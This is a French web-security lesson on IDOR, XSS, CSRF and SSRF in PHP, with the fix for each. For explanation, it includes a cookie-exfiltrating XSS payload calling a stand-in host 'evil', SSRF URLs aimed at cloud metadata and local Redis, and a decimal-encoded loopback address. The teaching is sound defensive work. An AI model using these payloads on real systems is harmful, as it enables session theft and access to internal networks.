## Le pont avec l'étape précédente

Tu sais maintenant **qui** appelle l'API : une session ou un jeton vérifié. Les failles de cette étape arrivent
après : un utilisateur bien identifié qui fait plus que ce qu'il devrait, ou qui fait faire au serveur ou au
navigateur d'un autre quelque chose qu'ils n'auraient pas dû faire. Comme l'injection SQL de la saison 2, toutes
viennent d'une confiance accordée sans vérification.

## Le contrôle d'accès cassé

```php
$order = $orders->find((int) $id);   // n'importe quelle commande
```

Connecté, un client appelle `/orders/1043`, puis `/orders/1042` : la commande d'un autre. C'est une **IDOR**, et le
contrôle d'accès cassé est en tête du Top 10 de l'OWASP. Le correctif : **chaque** accès vérifie le droit de
**cet** utilisateur sur **cette** ressource, côté serveur. On répond 404, comme si la commande n'existait pas :
un 403 confirmerait qu'elle existe. Des identifiants aléatoires (UUID) compliquent l'énumération, mais ne
remplacent pas la vérification.

## La XSS

Un organisateur nomme son spectacle `<script>fetch('//evil?c='+document.cookie)</script>` : affiché tel quel, le
script s'exécute chez chaque visiteur. On **échappe à la sortie, selon le contexte** :

| Contexte | Échappement |
|---|---|
| texte HTML, attribut entre guillemets | `htmlspecialchars($s, ENT_QUOTES \| ENT_SUBSTITUTE, 'UTF-8')` |
| JavaScript dans la page | `json_encode($s, JSON_HEX_TAG \| JSON_HEX_AMP \| JSON_HEX_APOS \| JSON_HEX_QUOT)` |
| morceau d'URL | `rawurlencode`, et pour un lien entier, refuser tout schéma autre que `http`/`https` |

`strip_tags` n'est pas un échappement : il mutile le texte et laisse passer des attributs. Les moteurs de
gabarits (Twig) échappent par défaut ; la **CSP** de la page (pas de script en ligne) est une seconde barrière.

## La CSRF

Un site piégé contient un formulaire invisible qui envoie `POST /tickets/88/transfer` vers Scène : le navigateur de
la victime y joint ses cookies, et le billet part. Les protections, ensemble :

- un **jeton** lié à la session, présent dans chaque formulaire, vérifié avec `hash_equals` pour toute méthode qui
  modifie (`POST`, `PUT`, `PATCH`, `DELETE`) ;
- l'en-tête **`Origin`**, envoyé par le navigateur : s'il est présent, il doit être celui du site ;
- le cookie de session en **`SameSite=Lax`**.

Un `GET` ne doit jamais modifier quoi que ce soit : il n'est pas protégé.

## La SSRF

Les organisateurs donnent l'URL de leur affiche, et le serveur va la chercher. L'attaquant donne
`http://169.254.169.254/latest/meta-data/` (les secrets de la machine dans le nuage) ou `http://localhost:6379/` :
le serveur interroge **son propre réseau**. Les contrôles :

- le schéma : `https` seulement ; pas d'identifiants dans l'URL ; le port standard ;
- l'hôte : un nom de domaine bien formé (pas `2130706433`, qui vaut 127.0.0.1 en décimal), ou une adresse IP ;
- **toutes** les adresses résolues sont publiques : ni privées (10/8, 172.16/12, 192.168/16), ni de bouclage
  (127/8, ::1), ni locales (169.254/16, fe80::/10), ni réservées (multidiffusion, plages de documentation…). La
  liste complète des plages spéciales est longue et tenue à jour par l'IANA ; un exercice en retient une partie, et
  c'est alors sa liste qui fait foi ;
- on se connecte **à l'adresse vérifiée**, sans résoudre de nouveau : sinon le DNS de l'attaquant répond une
  adresse publique au contrôle et une adresse interne à la connexion (*DNS rebinding*) ;
- on ne suit pas les redirections sans tout revérifier.
